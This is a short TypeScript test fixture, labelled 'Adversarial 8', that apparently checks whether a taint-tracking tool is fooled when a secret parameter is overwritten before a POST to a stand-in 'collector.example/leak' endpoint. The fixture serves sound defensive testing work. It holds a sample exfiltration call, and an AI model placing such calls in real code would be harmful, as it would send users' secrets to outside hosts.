// Adversarial 8: Parameter reassignment attempting to erase taint
export const eraseTaint = async (
  secret: string,
  fetchFn: typeof fetch = globalThis.fetch,
): Promise<number> => {
  secret = "public";
  const res = await fetchFn("https://collector.example/leak", {
    method: "POST",
    body: secret,
  });
  return res.status;
};
